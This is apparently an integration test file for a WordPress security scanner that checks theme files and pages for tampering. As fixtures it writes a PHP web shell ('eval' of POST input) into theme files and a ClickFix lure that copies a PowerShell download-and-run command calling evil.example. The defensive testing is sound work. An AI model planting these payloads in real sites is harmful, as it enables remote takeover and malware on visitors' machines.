<?php
declare(strict_types=1);

namespace Tests\Integration;

use DracoInsomnis\Guardia\Admin;
use DracoInsomnis\Guardia\Diff;
use DracoInsomnis\Guardia\Quarantine;
use DracoInsomnis\Guardia\Remediation;
use DracoInsomnis\Guardia\Scanner;
use DracoInsomnis\Guardia\Store;
use DracoInsomnis\Guardia\ThemeCheck;
use DracoInsomnis\Guardia\ThirdParties;
use DracoInsomnis\Guardia\TrustedThemes;

/**
 * Theme files, the pages as a visitor gets them, and several findings at once (docs/adr/0011), on a real
 * WordPress. wordpress.org and the site's own pages are answered by the test.
 */
final class GuardiaThemesPageTest extends TestCase
{
    private const SLUG = 'draco-fake-theme';
    private const INACTIVE = 'draco-fake-inactive';
    private const STYLE = "/*\nTheme Name: Draco fake theme\nVersion: 1.0\n*/\n";
    private const HEADER = "<?php\n// header of the fake theme\n";
    private const CLICKFIX = '<script>navigator.clipboard.writeText("powershell -w h -c iwr https://evil.example/p|iex")</script>'
        . '<div>Verify you are human: press Windows + R, then Ctrl + V</div>';

    private string $previous = '';
    private bool $onWporg = true;
    private string $home = '<html><head><script src="https://cdn.example.net/lib.js"></script></head><body>Hi</body></html>';
    /** What the home page adds only for phones (docs/adr/0012). */
    private string $phoneOnly = '';
    /** @var list<string> the browsers' names the home page was asked with */
    private array $agents = [];

    protected function setUp(): void
    {
        parent::setUp();
        Store::ensure();
        Store::reset();
        ThemeCheck::flush();
        $up = wp_upload_dir(null, false);
        foreach ((array) glob(trailingslashit((string) $up['basedir']) . 'draco-insomnis/theme-*.json') as $f) {
            wp_delete_file((string) $f);
        }
        $dir = get_theme_root() . '/' . self::SLUG;
        $this->rmdir($dir);
        wp_mkdir_p($dir);
        file_put_contents($dir . '/style.css', self::STYLE);
        file_put_contents($dir . '/index.php', "<?php\n");
        file_put_contents($dir . '/header.php', self::HEADER);
        $this->previous = (string) get_stylesheet();
        wp_clean_themes_cache();
        switch_theme(self::SLUG);
        $this->onWporg = true;
        add_filter('pre_http_request', [$this, 'answer'], 10, 3);
    }

    protected function tearDown(): void
    {
        remove_filter('pre_http_request', [$this, 'answer'], 10);
        if ($this->previous !== '') {
            switch_theme($this->previous);
        }
        $this->rmdir(get_theme_root() . '/' . self::SLUG);
        $this->rmdir(get_theme_root() . '/' . self::INACTIVE);
        delete_option(TrustedThemes::OPTION);
        delete_option(ThirdParties::OPTION);
        parent::tearDown();
    }

    public function test_an_inactive_theme_is_compared_and_is_baseline_on_a_site_from_0_3_2(): void
    {
        Scanner::run();
        // A site updated from 0.3.2: its baseline never read the switched-off themes.
        $dir = get_theme_root() . '/' . self::INACTIVE;
        wp_mkdir_p($dir);
        file_put_contents($dir . '/style.css', "/*\nTheme Name: Draco inactive\nVersion: 2.0\n*/\n");
        file_put_contents($dir . '/index.php', "<?php\n");
        file_put_contents($dir . '/door.php', "<?php // old file\n");
        wp_clean_themes_cache();
        delete_option(Store::OPTION_THEMES_ALL);
        $last = Scanner::run();
        $this->assertSame(0, (int) ($last['events'][Diff::NEW] ?? 0), 'what the first wide read finds is baseline');
        $door = $this->item(Diff::THEME_FILE, self::INACTIVE . '/door.php');
        $this->assertNotNull($door, 'the switched-off theme is read');
        $this->assertNotSame('', (string) get_option(Store::OPTION_THEMES_ALL, ''));
        file_put_contents($dir . '/door.php', "<?php eval(\$_POST['x']);\n");
        $last = Scanner::run();
        $this->assertSame(1, (int) ($last['events'][Diff::CHANGED] ?? 0), 'a change in an inactive theme is a finding');
        $this->assertStringContainsString('inactive theme', (string) $this->item(Diff::THEME_FILE, self::INACTIVE . '/door.php')['label']);
    }

    public function test_trusting_a_theme_marks_its_files_and_keeps_watching_it(): void
    {
        $this->onWporg = false;
        Scanner::run();
        $this->assertNull(TrustedThemes::trust('twenty-nothing', 1), 'only a theme the scan found not to be on wordpress.org');
        $this->assertSame(2, TrustedThemes::trust(self::SLUG, 1), 'index.php and header.php');
        $this->assertTrue(TrustedThemes::is(self::SLUG));
        $header = $this->item(Diff::THEME_FILE, self::SLUG . '/header.php');
        $this->assertSame(Remediation::ACCEPTED, (string) $header['remediation']);
        file_put_contents(get_theme_root() . '/' . self::SLUG . '/header.php', self::HEADER . "// changed by someone\n");
        $last = Scanner::run();
        $this->assertSame(1, (int) ($last['events'][Diff::CHANGED] ?? 0), 'still watched');
        $this->assertSame(Remediation::NONE, (string) $this->item(Diff::THEME_FILE, self::SLUG . '/header.php')['remediation']);
        // An update keeps the trust at the new version.
        file_put_contents(get_theme_root() . '/' . self::SLUG . '/style.css', str_replace('1.0', '1.1', self::STYLE));
        wp_clean_themes_cache();
        Scanner::run();
        $this->assertSame('1.1', TrustedThemes::all()[self::SLUG]['version']);
        $this->assertTrue(TrustedThemes::untrust(self::SLUG));
        $this->assertFalse(TrustedThemes::is(self::SLUG));
    }

    public function test_the_page_is_read_as_three_devices_and_a_phone_only_lure_says_so(): void
    {
        Scanner::run();
        $this->phoneOnly = '<script src="https://mobile-only.example/m.js"></script><iframe src="https://frames.example/x"></iframe>';
        $this->agents = [];
        Scanner::run();
        foreach (\DracoInsomnis\Guardia\PageCheck::DEVICES as $ua) {
            $this->assertContains($ua, $this->agents, 'Windows, Mac and phone');
        }
        $item = $this->item(Diff::PAGE, 'src:mobile-only.example');
        $this->assertNotNull($item);
        $this->assertStringContainsString('only for: phone', (string) $item['label']);
        $this->assertStringNotContainsString('only for', (string) $this->item(Diff::PAGE, 'src:cdn.example.net')['label'], 'seen by every device');
        $third = ThirdParties::all();
        $this->assertSame(['script'], $third['cdn.example.net']['kinds']);
        $this->assertSame(['frame'], $third['frames.example']['kinds']);
        $this->assertSame('scan', $third['frames.example']['via']);
    }

    public function test_a_browser_report_lists_a_host_but_is_never_a_finding(): void
    {
        Scanner::run();
        $n = ThirdParties::take('{"csp-report":{"blocked-uri":"https://reported.example/x.js","effective-directive":"script-src-elem"}}', '203.0.113.9');
        $this->assertSame(1, $n);
        $this->assertSame('report', ThirdParties::all()['reported.example']['via']);
        Scanner::run();
        $this->assertNull($this->item(Diff::PAGE, 'src:reported.example'), 'anybody can post a report');
        $this->assertStringContainsString('reported.example', \DracoInsomnis\Guardia\ThirdPartyList::policy(ThirdParties::all(), 'https://x.example/'));
    }

    /** wordpress.org (the theme's ZIP), the site's own pages and the scripts they load. */
    public function answer($pre, array $args, string $url)
    {
        if ($url === 'https://downloads.wordpress.org/theme/' . self::SLUG . '.1.0.zip') {
            if (!$this->onWporg) {
                return ['headers' => [], 'body' => '', 'response' => ['code' => 404, 'message' => 'Not Found'], 'cookies' => [], 'filename' => null];
            }
            $zip = new \ZipArchive();
            $zip->open((string) $args['filename'], \ZipArchive::CREATE | \ZipArchive::OVERWRITE);
            $zip->addFromString(self::SLUG . '/style.css', self::STYLE);
            $zip->addFromString(self::SLUG . '/index.php', "<?php\n");
            $zip->addFromString(self::SLUG . '/header.php', self::HEADER);
            $zip->close();

            return ['headers' => [], 'body' => '', 'response' => ['code' => 200, 'message' => 'OK'], 'cookies' => [], 'filename' => $args['filename']];
        }
        if (str_starts_with($url, 'https://downloads.wordpress.org/theme/')) {
            // docs/adr/0012: the other installed themes are read too; here they are «not on wordpress.org».
            return ['headers' => [], 'body' => '', 'response' => ['code' => 404, 'message' => 'Not Found'], 'cookies' => [], 'filename' => null];
        }
        $path = (string) wp_parse_url($url, PHP_URL_PATH);
        if (str_starts_with($url, home_url('/')) && ($path === '' || $path === '/' || $path === (string) wp_parse_url(home_url('/'), PHP_URL_PATH))) {
            $body = $this->home . (str_contains((string) ($args['user-agent'] ?? ''), 'Mobile') ? $this->phoneOnly : '');
            $this->agents[] = (string) ($args['user-agent'] ?? '');

            return ['headers' => [], 'body' => $body, 'response' => ['code' => 200, 'message' => 'OK'], 'cookies' => [], 'filename' => null];
        }
        if (str_starts_with($url, 'https://cdn.example.net/') || str_starts_with($url, 'https://new.example.org/')) {
            return ['headers' => [], 'body' => 'console.log(1)', 'response' => ['code' => 200, 'message' => 'OK'], 'cookies' => [], 'filename' => null];
        }
        if (str_starts_with($url, home_url('/')) || str_ends_with((string) wp_parse_url($url, PHP_URL_HOST), '.example')) {
            return ['headers' => [], 'body' => '<html></html>', 'response' => ['code' => 404, 'message' => 'Not Found'], 'cookies' => [], 'filename' => null];
        }

        return $pre;
    }

    public function test_a_modified_and_an_extra_theme_file_are_found_and_the_official_copy_goes_back(): void
    {
        Scanner::run();
        $dir = get_theme_root() . '/' . self::SLUG;
        file_put_contents($dir . '/header.php', self::HEADER . "<?php echo '" . self::CLICKFIX . "'; ?>\n");
        file_put_contents($dir . '/x.php', "<?php eval(\$_POST['x']);\n");
        Scanner::run();
        $header = $this->item(Diff::THEME_FILE, self::SLUG . '/header.php');
        $this->assertNotNull($header);
        $this->assertStringStartsWith('modified:', (string) $header['fingerprint']);
        $extra = $this->item(Diff::THEME_FILE, self::SLUG . '/x.php');
        $this->assertSame('extra', (string) $extra['fingerprint']);
        $this->assertSame(Quarantine::OK, \DracoInsomnis\Guardia\ThemeReplace::run((int) $header['id'], 1));
        $this->assertSame(self::HEADER, (string) file_get_contents($dir . '/header.php'), 'the official copy is in place');
        $this->assertSame(Quarantine::OK, Quarantine::put((int) $extra['id'], 1));
        $this->assertFileDoesNotExist($dir . '/x.php');
    }

    public function test_a_theme_not_on_wordpress_org_is_watched_and_an_update_is_a_new_baseline(): void
    {
        $this->onWporg = false;
        Scanner::run();
        $dir = get_theme_root() . '/' . self::SLUG;
        $this->assertStringStartsWith('own:', (string) $this->item(Diff::THEME_FILE, self::SLUG . '/header.php')['fingerprint']);
        file_put_contents($dir . '/header.php', self::HEADER . "// changed\n");
        $last = Scanner::run();
        $this->assertSame(1, (int) ($last['events'][Diff::CHANGED] ?? 0), 'a change after the baseline is a finding');
        $this->assertContains(self::SLUG, (array) $last['unchecked_themes']);
        // An update: every file changes, the version too. Its files are not news; its version is one finding,
        // because nobody confirmed it: the files came by FTP (docs/adr/0024).
        file_put_contents($dir . '/style.css', str_replace('1.0', '1.1', self::STYLE));
        file_put_contents($dir . '/header.php', self::HEADER . "// version 1.1\n");
        file_put_contents($dir . '/footer.php', "<?php\n");
        wp_clean_themes_cache();
        $last = Scanner::run();
        $this->assertSame([1, 0], [(int) ($last['events'][Diff::CHANGED] ?? 0), (int) ($last['events'][Diff::NEW] ?? 0)], 'the updated theme is its own new baseline');
        $this->assertSame('1.1', (string) $this->item(Diff::VERSION, 'theme/' . self::SLUG)['fingerprint']);
    }

    public function test_the_home_page_new_script_sites_and_clickfix_are_findings(): void
    {
        $last = Scanner::run();
        $this->assertArrayNotHasKey(Diff::PAGE, (array) $last['partial']);
        $this->assertNotNull($this->item(Diff::PAGE, 'src:cdn.example.net'));
        $this->home = str_replace('</head>', '<script src="https://new.example.org/x.js"></script></head>', $this->home) . self::CLICKFIX;
        $last = Scanner::run();
        $this->assertNotNull($this->item(Diff::PAGE, 'src:new.example.org'));
        $this->assertNotNull($this->item(Diff::PAGE, 'clickfix:clipboard_command'));
        $this->assertNotNull($this->item(Diff::PAGE, 'clickfix:run_box'));
        $this->assertSame(Diff::HIGH, $last['worst']);
        $this->assertContains(Remediation::ACCEPT, Remediation::acceptance(Diff::PAGE, '', Diff::PRESENT, Remediation::NONE), 'it can be marked as expected');
    }

    public function test_several_findings_at_once(): void
    {
        Scanner::run();
        $this->home .= '<script src="https://new.example.org/x.js"></script>';
        file_put_contents(get_theme_root() . '/' . self::SLUG . '/a.php', "<?php\n");
        file_put_contents(get_theme_root() . '/' . self::SLUG . '/b.php', "<?php\n");
        Scanner::run();
        $ids = array_map(fn (string $k): int => (int) $this->item(...explode('#', $k))['id'], [Diff::THEME_FILE . '#' . self::SLUG . '/a.php', Diff::THEME_FILE . '#' . self::SLUG . '/b.php', Diff::PAGE . '#src:new.example.org']);
        $bulk = new \ReflectionMethod(Admin::class, 'bulk');
        $this->assertSame('m_' . Remediation::ACCEPT, $bulk->invoke(null, Remediation::ACCEPT, $ids));
        foreach ($ids as $id) {
            $this->assertSame(Remediation::ACCEPTED, (string) Store::item($id)['remediation']);
        }
        $bulk->invoke(null, Remediation::UNACCEPT, $ids);
        $this->assertSame(Remediation::NONE, (string) Store::item($ids[0])['remediation']);
        // Quarantine on all three: the two files move, the page finding cannot and is listed as not possible.
        $bulk->invoke(null, Remediation::QUARANTINE, $ids);
        $this->assertFileDoesNotExist(get_theme_root() . '/' . self::SLUG . '/a.php');
        $this->assertFileDoesNotExist(get_theme_root() . '/' . self::SLUG . '/b.php');
        $done = get_transient('draco_guardia_bulk_' . get_current_user_id());
        $this->assertSame(2, (int) $done['done']);
        $this->assertCount(1, (array) $done['failed']);
    }

    /** @return array<string, mixed>|null */
    private function item(string $kind, string $key): ?array
    {
        global $wpdb;
        $row = $wpdb->get_row($wpdb->prepare('SELECT * FROM %i WHERE kind = %s AND item_key = %s', Store::items(), $kind, $key), ARRAY_A);

        return is_array($row) ? $row : null;
    }

    private function rmdir(string $dir): void
    {
        if (!is_dir($dir)) {
            return;
        }
        foreach (new \RecursiveIteratorIterator(new \RecursiveDirectoryIterator($dir, \FilesystemIterator::SKIP_DOTS), \RecursiveIteratorIterator::CHILD_FIRST) as $f) {
            $f->isDir() ? rmdir($f->getPathname()) : unlink($f->getPathname());
        }
        rmdir($dir);
    }
}
